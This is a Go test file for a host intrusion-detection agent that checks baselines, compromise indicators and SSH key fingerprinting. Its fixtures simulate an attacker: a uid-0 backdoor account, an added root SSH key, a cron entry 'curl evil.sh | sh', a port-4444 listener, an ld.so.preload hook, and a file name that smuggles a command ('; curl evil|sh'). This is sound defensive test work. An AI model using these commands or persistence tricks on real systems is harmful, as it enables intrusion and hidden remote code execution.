package check

import (
	"crypto/ed25519"
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/boxwarden/agent/finding"
	"golang.org/x/crypto/ssh"
)

func write(t *testing.T, root, path, content string) {
	t.Helper()
	p := filepath.Join(root, path)
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

const tcpHeader = "  sl  local_address rem_address   st\n"

func testAuthorizedKey(t *testing.T, n int) (line, fingerprint string) {
	t.Helper()
	var seed [ed25519.SeedSize]byte
	binary.BigEndian.PutUint64(seed[:], uint64(n))
	key, err := ssh.NewPublicKey(ed25519.NewKeyFromSeed(seed[:]).Public())
	if err != nil {
		t.Fatal(err)
	}
	sum := sha256.Sum256(key.Marshal())
	return string(ssh.MarshalAuthorizedKey(key)), "SHA256:" + base64.RawStdEncoding.EncodeToString(sum[:])
}

func TestCollectAndDiff(t *testing.T) {
	root := t.TempDir()
	write(t, root, "etc/passwd", "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\nalice:x:1000:1000::/home/alice:/bin/bash\n")
	write(t, root, "etc/group", "sudo:x:27:alice\nusers:x:100:bob\n")
	aliceKey, aliceFP := testAuthorizedKey(t, 1)
	write(t, root, "home/alice/.ssh/authorized_keys", "# comment\n"+aliceKey)
	write(t, root, "etc/cron.d/backup", "0 3 * * * root /usr/local/bin/backup\n")
	write(t, root, "proc/net/tcp", tcpHeader+"0: 00000000:0016 00000000:0000 0A\n1: 0100007F:1F90 00000000:0000 0A\n2: 0100007F:9C40 0100007F:0016 01\n")
	write(t, root, "usr/bin/passwd", "")
	if err := os.Chmod(filepath.Join(root, "usr/bin/passwd"), os.ModeSetuid|0o755); err != nil {
		t.Fatal(err)
	}

	base := Collect(root)
	for cat, key := range map[string]string{
		"user":        "alice",
		"ssh-key":     "alice " + aliceFP,
		"sudo-member": "sudo:alice",
		"file":        "/etc/cron.d/backup",
		"suid":        "/usr/bin/passwd",
		"port":        "tcp 0.0.0.0:22",
	} {
		if _, ok := base[cat][key]; !ok {
			t.Errorf("%s: missing %q in %v", cat, key, base[cat])
		}
	}
	if _, ok := base["user"]["www-data"]; ok {
		t.Error("nologin user must not be a login-capable user")
	}
	if _, ok := base["port"]["tcp 127.0.0.1:40000"]; ok {
		t.Error("established connection counted as listening")
	}
	if fs := Diff(base, base); len(fs) != 0 {
		t.Fatalf("diff of identical snapshots: %v", fs)
	}

	// Attacker: root uid-0 twin, key in root's authorized_keys, modified cron, new listener.
	write(t, root, "etc/passwd", "root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\nsysupd:x:0:0::/nonexistent:/bin/sh\n")
	rootKey, rootFP := testAuthorizedKey(t, 2)
	write(t, root, "root/.ssh/authorized_keys", rootKey)
	write(t, root, "etc/cron.d/backup", "* * * * * root curl evil.sh | sh\n")
	write(t, root, "proc/net/tcp", tcpHeader+"0: 00000000:0016 00000000:0000 0A\n1: 00000000:115C 00000000:0000 0A\n")

	got := map[string]finding.Severity{}
	for _, f := range Diff(base, Collect(root)) {
		got[f.Title] = f.Severity
	}
	want := map[string]finding.Severity{
		"Login-capable user added since baseline: sysupd":                              finding.Critical,
		"SSH authorized key added since baseline: root " + rootFP:                      finding.High,
		"Cron/systemd/sudoers/preload file changed since baseline: /etc/cron.d/backup": finding.High,
		"Listening port added since baseline: tcp 0.0.0.0:4444":                        finding.Medium,
	}
	for title, sev := range want {
		if got[title] != sev {
			t.Errorf("want %q (%s), got findings %v", title, sev, got)
		}
	}
	if len(got) != len(want) {
		t.Errorf("unexpected extra findings: %v", got)
	}
}

func TestKeyFingerprint(t *testing.T) {
	key, want := testAuthorizedKey(t, 0)
	line := `command="echo fixture label",no-pty ` + strings.TrimSpace(key) + " fixture@host"
	if got := keyFingerprint(line); got != want {
		t.Errorf("valid key with options: fingerprint %q, want %q", got, want)
	}
	if got := keyFingerprint(line + strings.Repeat("a", 16<<10)); got != want {
		t.Errorf("valid key with a long comment: fingerprint %q, want %q", got, want)
	}
	for _, line := range []string{"# comment", "plain text", "ssh-ed25519 aGVsbG8=", strings.Replace(key, "ssh-ed25519", "ssh-rsa", 1)} {
		if got := keyFingerprint(line); got != "" {
			t.Errorf("unexpected fingerprint for malformed input %q", line)
		}
	}
}

func TestHybridKeyFingerprint(t *testing.T) {
	for _, kind := range []string{"ssh-mldsa44-ed25519", "ssh-mldsa44-ed25519@openssh.com"} {
		blob := ssh.Marshal(struct {
			Kind string
			Data []byte
		}{kind, make([]byte, 1312+32)})
		line := `command="echo \\" fixture",no-pty ` + kind + " " + base64.StdEncoding.EncodeToString(blob)
		sum := sha256.Sum256(blob)
		want := "SHA256:" + base64.RawStdEncoding.EncodeToString(sum[:])
		if got := keyFingerprint(line); got != want {
			t.Errorf("valid %s key with options: fingerprint %q, want %q", kind, got, want)
		}
		if got := keyFingerprint(kind + " " + base64.StdEncoding.EncodeToString(blob[:len(blob)-1])); got != "" {
			t.Errorf("truncated %s must not have a fingerprint", kind)
		}
	}
}

func TestIOCReportsIncompleteSSHKeysAlongsideOtherFindings(t *testing.T) {
	root := t.TempDir()
	write(t, root, "etc/passwd", "alice:x:1000:1000::/home/alice:/bin/bash\n")
	baseline := filepath.Join(root, "baseline.json")
	if err := SaveBaseline(baseline, Collect(root)); err != nil {
		t.Fatal(err)
	}
	var keys strings.Builder
	for n := range maxSSHKeysPerFile + 1 {
		key, _ := testAuthorizedKey(t, n)
		keys.WriteString(key)
		keys.WriteString(key) // duplicates don't consume the entry budget
		keys.WriteString("invalid entry\n")
	}
	write(t, root, "home/alice/.ssh/authorized_keys", keys.String())
	write(t, root, "etc/cron.d/fixture", "# new cron file\n")
	findings, err := ioc(root, baseline)
	if err != nil {
		t.Fatal(err)
	}
	counts := map[string]int{}
	for _, f := range findings {
		counts[f.ID]++
	}
	if counts["ioc.ssh-key"] != maxSSHKeysPerFile || counts[IOCSSHKeysIncomplete] != 1 || counts["ioc.file"] != 1 {
		t.Fatalf("expected bounded SSH findings, one coverage warning and the cron finding, got %v", counts)
	}
}

func TestCollectSSHKeysHonorsHostBudget(t *testing.T) {
	root := t.TempDir()
	homes := map[string]string{}
	var keyFile strings.Builder
	for n := range maxSSHKeysPerFile {
		key, _ := testAuthorizedKey(t, n)
		keyFile.WriteString(key)
	}
	for n := range maxSSHKeysPerHost/maxSSHKeysPerFile + 1 {
		user := fmt.Sprintf("user%d", n)
		home := "/home/" + user
		homes[user] = home
		write(t, root, filepath.Join(home, ".ssh", "authorized_keys2"), keyFile.String())
	}
	keys := map[string]string{}
	if !collectSSHKeys(root, homes, keys) || len(keys) != maxSSHKeysPerHost {
		t.Fatalf("expected incomplete coverage with %d entries, got %d", maxSSHKeysPerHost, len(keys))
	}
}

func TestCollectSSHKeysHonorsReadLimit(t *testing.T) {
	root := t.TempDir()
	key, fp := testAuthorizedKey(t, 0)
	write(t, root, "home/alice/.ssh/authorized_keys", key+"#"+strings.Repeat(" ", maxSSHKeyFileBytes)+"\n")
	keys := map[string]string{}
	if !collectSSHKeys(root, map[string]string{"alice": "/home/alice"}, keys) || len(keys) != 1 || keys["alice "+fp] == "" {
		t.Fatal("expected incomplete coverage with the key read before the byte limit")
	}
}

func TestLive(t *testing.T) {
	root := t.TempDir()
	write(t, root, "etc/ld.so.preload", "/lib/x86_64-linux-gnu/libhide.so\n")
	for pid, exe := range map[string]string{"4242": "/dev/shm/.x", "4243": "/dev/shm/.x", "500": "/usr/sbin/nginx (deleted)", "1": "/usr/lib/systemd/systemd"} {
		os.MkdirAll(filepath.Join(root, "proc", pid), 0o755)
		if err := os.Symlink(exe, filepath.Join(root, "proc", pid, "exe")); err != nil {
			t.Fatal(err)
		}
	}

	got := map[string]finding.Severity{}
	for _, f := range Live(root) {
		got[f.ID+" "+f.Title] = f.Severity
	}
	want := map[string]finding.Severity{
		"ioc.ld-preload /etc/ld.so.preload is not empty":                                          finding.High,
		"ioc.suspicious-process Process running from a temp dir: /dev/shm/.x":                     finding.High,
		"ioc.suspicious-process Process running from a deleted binary: /usr/sbin/nginx (deleted)": finding.Low,
	}
	if len(got) != len(want) {
		t.Fatalf("got %v", got)
	}
	for k, sev := range want {
		if got[k] != sev {
			t.Errorf("want %q (%s), got %v", k, sev, got)
		}
	}
}

func TestSUIDUnusual(t *testing.T) {
	root := t.TempDir()
	write(t, root, "tmp/.x; curl evil|sh", "")
	write(t, root, "usr/bin/passwd", "")
	snap := Snapshot{"suid": {"/tmp/.x; curl evil|sh": "", "/usr/bin/passwd": ""}}
	defer func(u int) { rootUID = u }(rootUID)
	rootUID = os.Getuid()
	fs := suidUnusual(root, snap)
	if len(fs) != 1 || fs[0].Fix != `ls -l '/tmp/.x; curl evil|sh'; sudo rm '/tmp/.x; curl evil|sh'   # then assume compromise` {
		t.Fatalf("%+v", fs)
	}
}
